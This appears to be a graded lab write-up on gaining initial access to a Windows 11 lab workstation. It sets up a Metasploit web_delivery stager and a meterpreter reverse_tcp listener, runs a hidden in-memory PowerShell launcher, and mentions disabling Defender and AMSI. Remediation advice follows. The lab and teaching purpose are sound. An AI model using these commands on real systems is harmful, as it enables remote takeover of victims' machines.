# Initial Access: RAT to Kali C2

**Graded Task 3 (required)**
**Technique:** T1059.001 PowerShell, T1105 Ingress Tool Transfer, T1204 User Execution
**Attacker:** Kali `192.168.77.2` · **Target:** ws08-win11 `192.168.77.100`

## Overview

Every intrusion begins with a foothold. In the real world that is a phishing attachment, a trojanized installer, or an exposed service exploited months earlier. In this lab it is a RAT executed on the Windows 11 workstation that opens a command channel back to Kali.

The payload is a **reverse (callback) payload**: the victim initiates the connection outbound to the operator rather than the operator connecting in. This matters because the victim's inbound firewall and NAT become irrelevant, and the traffic looks like ordinary outbound activity instead of an inbound attack.

Rather than drop an executable, this foothold was established with Metasploit `web_delivery`. The victim runs a short PowerShell command that pulls a stager from the Kali web server and loads the meterpreter agent directly into memory, so no payload file is ever written to disk.

## Steps

### 1. Stand up the stager and listener on Kali

`web_delivery` hosts the stager and starts the matching handler in one step, then prints the command to run on the target:

```
use exploit/multi/script/web_delivery
set TARGET 2
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.77.2
set LPORT 6004
set SRVHOST 192.168.77.2
set SRVPORT 8080
run
```

The module returns the stager URL and the one-line PowerShell command to execute on the workstation, and keeps the handler listening for the callback:

<img width="1265" height="345" alt="web_delivery serving the stager and the meterpreter session opening" src="https://github.com/user-attachments/assets/07b4ec99-4fb3-4ea5-8070-3b963f9c2e78" />

### 2. Execute on the workstation

The generated `powershell.exe -nop -w hidden -e <base64>` command was run on ws08-win11 to trigger the callback. The command fetches the stager over HTTP from Kali and runs it in memory, and the handler catches the resulting session.

**Lab note:** delivery is simulated here. With no second operator available to run the payload, the workstation was reached over RDP using the valid local admin account and the command was executed directly. In a real intrusion this step would be a phishing lure or a trojanized download. Windows Defender real-time protection was disabled on the lab box beforehand, because the default stager is signatured and AMSI would otherwise block it; evasion is out of scope for this task, which tests the callback and the foothold.

### 3. Interact with the session

With the session open, `sysinfo` and `getuid` confirm the host and the account the agent runs as:

<img width="517" height="270" alt="sysinfo and getuid output showing WS08 Docker" src="https://github.com/user-attachments/assets/2515a216-d33f-4144-aa13-05c5f2926e66" />

`getuid` returns `WS08\Docker`, the workstation local admin, which is the context the RAT runs in.

## What this reveals to an attacker

The foothold is code execution on a single workstation as a local administrator, and nothing more. `WS08\Docker` has no domain rights, no tickets, and no keys. Its value is the command channel and the position it provides: a place inside the network to enumerate the domain and launch the Kerberos attacks that follow. The gap between code on one box and control of the domain is what the rest of this engagement closes.

The callback's four-tuple is the workstation `192.168.77.100` connecting outbound to the listener at `192.168.77.2:6004`. Because the victim opened that connection, no inbound rule was needed and the activity blends with normal outbound traffic. Loading the agent in memory means no executable landed on disk for a file scanner to find.

## Remediation

- **Application control (allow-listing)** such as WDAC or AppLocker stops unapproved binaries, though a fileless PowerShell stager also requires script controls to fully address.
- **AMSI and EDR** provide behavioral detection of the in-memory stager, which on-disk antivirus misses.
- **PowerShell hardening**: Constrained Language Mode plus script block logging to limit and record stager execution.
- **Egress filtering and segmentation** stop the callback even if the code runs. A workstation reaching out to a host that is not its domain controller is the signal to watch for.
- **User awareness**: the oldest fix, users not executing untrusted content.
